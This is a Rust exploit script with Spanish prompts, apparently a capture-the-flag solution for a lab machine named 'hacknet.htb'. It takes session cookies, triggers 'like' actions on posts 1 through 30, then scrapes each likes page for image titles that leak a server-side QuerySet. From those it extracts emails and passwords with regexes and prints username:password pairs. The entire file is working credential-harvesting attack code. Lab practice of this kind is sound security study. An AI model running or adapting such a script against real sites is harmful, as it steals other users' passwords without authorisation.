use reqwest::blocking::Client;
use reqwest::header::{HeaderMap, HeaderValue, COOKIE, USER_AGENT};
use regex::Regex;
use html_escape::decode_html_entities;
use std::collections::HashSet;
use std::time::Duration;
use std::io::{self, Write};

fn main() -> Result<(), Box<dyn std::error::Error>> {
    print!("Ingrese la URL del servidor (ej: http://hacknet.htb): ");
    io::stdout().flush()?;
    let mut url_servidor = String::new();
    io::stdin().read_line(&mut url_servidor)?;
    let url_servidor = url_servidor.trim();

    if url_servidor.is_empty() {
        eprintln!("Error: La URL del servidor no puede estar vacía");
        std::process::exit(1);
    }

    print!("Ingrese el csrftoken: ");
    io::stdout().flush()?;
    let mut csrftoken = String::new();
    io::stdin().read_line(&mut csrftoken)?;
    let csrftoken = csrftoken.trim();

    if csrftoken.is_empty() {
        eprintln!("Error: El csrftoken no puede estar vacío");
        std::process::exit(1);
    }

    print!("Ingrese el sessionid: ");
    io::stdout().flush()?;
    let mut sessionid = String::new();
    io::stdin().read_line(&mut sessionid)?;
    let sessionid = sessionid.trim();

    if sessionid.is_empty() {
        eprintln!("Error: El sessionid no puede estar vacío");
        std::process::exit(1);
    }

    let valor_cookies = format!("csrftoken={}; sessionid={}", csrftoken, sessionid);

    let mut encabezados_http = HeaderMap::new();
    encabezados_http.insert(COOKIE, HeaderValue::from_str(&valor_cookies)?);
    encabezados_http.insert(USER_AGENT, HeaderValue::from_static("rust-reqwest/0.11"));

    let cliente_http = Client::builder()
        .default_headers(encabezados_http)
        .timeout(Duration::from_secs(10))
        .build()?;

    let patron_titulo_imagen = Regex::new(r#"<img [^>]*title="([^"]*)""#).unwrap();
    let patron_correo = Regex::new(r"'correo': '([^']*)'").unwrap();
    let patron_contrasena = Regex::new(r"'contras': '([^']*)'").unwrap();

    let mut usuarios_encontrados: HashSet<String> = HashSet::new();

    for indice_publicacion in 1..=30 {
        let _ = cliente_http.get(&format!("{}/like/{}", url_servidor, indice_publicacion)).send();

        let respuesta_http = cliente_http.get(&format!("{}/likes/{}", url_servidor, indice_publicacion)).send()?;
        let mut contenido_html = respuesta_http.text()?;

        let mut titulos_imagenes: Vec<String> = patron_titulo_imagen.captures_iter(&contenido_html)
            .map(|captura| captura[1].to_string())
            .collect();

        if titulos_imagenes.is_empty() {
            continue;
        }

        let mut ultimo_titulo = decode_html_entities(&titulos_imagenes[titulos_imagenes.len()-1]).to_string();

        if !ultimo_titulo.contains("<QuerySet") {
            let _ = cliente_http.get(&format!("{}/like/{}", url_servidor, indice_publicacion)).send();
            let segunda_respuesta = cliente_http.get(&format!("{}/likes/{}", url_servidor, indice_publicacion)).send()?;
            contenido_html = segunda_respuesta.text()?;
            titulos_imagenes = patron_titulo_imagen.captures_iter(&contenido_html)
                .map(|captura| captura[1].to_string())
                .collect();
            if !titulos_imagenes.is_empty() {
                ultimo_titulo = decode_html_entities(&titulos_imagenes[titulos_imagenes.len()-1]).to_string();
            }
        }

        let correos_electronicos: Vec<String> = patron_correo.captures_iter(&ultimo_titulo)
            .map(|captura| captura[1].to_string())
            .collect();
        let contrasenas: Vec<String> = patron_contrasena.captures_iter(&ultimo_titulo)
            .map(|captura| captura[1].to_string())
            .collect();

        for (correo_actual, contrasena_actual) in correos_electronicos.into_iter().zip(contrasenas.into_iter()) {
            let nombre_usuario = correo_actual.split('@').next().unwrap_or(&correo_actual);
            usuarios_encontrados.insert(format!("{}:{}", nombre_usuario, contrasena_actual));
        }
    }

    for credencial in &usuarios_encontrados {
        println!("{}", credencial);
    }

    Ok(())
}